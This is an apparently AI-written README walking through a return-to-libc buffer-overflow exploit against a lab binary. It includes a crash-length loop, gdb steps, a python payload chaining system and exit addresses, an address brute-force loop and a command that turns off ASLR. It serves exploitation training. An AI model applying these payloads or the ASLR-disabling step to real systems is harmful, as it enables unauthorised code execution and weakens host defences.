# Return_to_lib_attack3 — README

This document collects useful commands and guidance for finding a buffer overflow / return-to-libc style vulnerability in the `Return_to_lib_attack3` binary. Use the snippets below as a quick reference when experimenting locally in a safe, controlled environment (VM or container).

> **Safety note:** only test binaries you own or have explicit permission to test. Exploitation techniques shown here are for educational/research use only.

---

## 1. Find the buffer limit (crash length)

Run a loop that increments the submitted string length until the program crashes (signal `139` = `SIGSEGV`). The command prints the number of bytes that caused the crash.

```bash
str=""; for i in {1..100}; do
  str="${str}A"
  ./Return_to_lib_attack3 ${str} > /dev/null
  status=$?
  [ $status -eq 139 ] && { echo $str | wc -c ; break; }
done;
```

## 2. Disassemble `main` to inspect the function

Dump the disassembly of `main` and show 32 lines after the label to inspect prologue/epilogue and stack usage.

```bash
objdump -d Return_to_lib_attack3 | grep \<main\> -A 32
```

## 3. Export environment variables (for placing payload data at predictable addresses)

Place variables in the environment — these often live at higher addresses in the process memory map.

```bash
export VAR=value
```

## 4. Start `gdb` for interactive debugging

```bash
gdb -q Return_to_lib_attack3
```

Example break/run commands inside `gdb`:

```text
(gdb) break main
(gdb) run 1
```

## 5. Examine memory using the `ESP` register

Read memory starting at the address in the stack pointer (`$esp`) — here we inspect 500 bytes as strings (useful while debugging after a crash or while `run` is paused).

```text
(gdb) x/500s $esp
```

## 6. Print function addresses

If `system` (or `exit`) is present and resolved in the binary's symbol table, print its runtime address from inside gdb:

```text
(gdb) p system
(gdb) p exit
```

> If the symbol is dynamically linked, you may need to run until the dynamic linker resolves it or set a breakpoint after it is loaded.

## 7. Construct a return-to-libc payload

Typical layout: padding to overwrite saved return, then the little-endian addresses for `system`, `exit`, and a pointer to a string (e.g. an environment variable or `"/bin/sh"`).

Replace `<system address>`, `<exit address>`, and `<variable address>` with the actual 32-bit little-endian addresses you discovered.

```bash
./Return_to_lib_attack3 "$(python3 -c 'import sys; sys.stdout.buffer.write(b"A"*28); sys.stdout.buffer.write((<system address>).to_bytes(4,"little")); sys.stdout.buffer.write((<exit address>).to_bytes(4,"little")); sys.stdout.buffer.write((<variable address>).to_bytes(4,"little"))')"
```

> Adjust the `A` count (`28` above) to match the offset required to reach the saved return address in this binary.

## 8. Brute-force a nearby memory address for the variable pointer

If you suspect the environment variable or string is near a known base address, iterate downward from a starting address to attempt nearby addresses. Replace `<start_mem>`, `<system_memaddress>`, and `<exit_memaddress>` with values you found.

```bash
for i in $(seq 0 25); do
  addr=$((<start_mem> - i))
  ./Return_to_lib_attack3 "$(
    python3 -c '
import sys
addr = int(sys.argv[1])
sys.stdout.buffer.write(b"A"*28)
sys.stdout.buffer.write((<system_memaddress>).to_bytes(4,"little"))
sys.stdout.buffer.write((<exit_memaddress>).to_bytes(4,"little"))
sys.stdout.buffer.write((addr).to_bytes(4,"little"))
    ' $addr
  )"
done
```

This will try addresses from `<start_mem>` down to `<start_mem> - 25` (one-by-one) as the variable pointer.

---

## Tips & troubleshooting

* Use `readelf -s` and `ldd` to inspect dynamic symbols and library dependencies.
* If ASLR is enabled, addresses will vary between runs — you can disable ASLR temporarily (on Linux) with `echo 0 | sudo tee /proc/sys/kernel/randomize_va_space` for local testing.
* Make sure the architecture (32-bit vs 64-bit) matches your address sizes — the sample uses 32-bit little-endian `.to_bytes(4, "little")`.
* When address printing in `gdb` shows `0x0` or unresolved symbols, ensure the binary is actually linked to the library in question and that it's been loaded by the dynamic linker.

---

If you want this exported as a standalone `README.md` file in the workspace, say so and I can save a file for you.
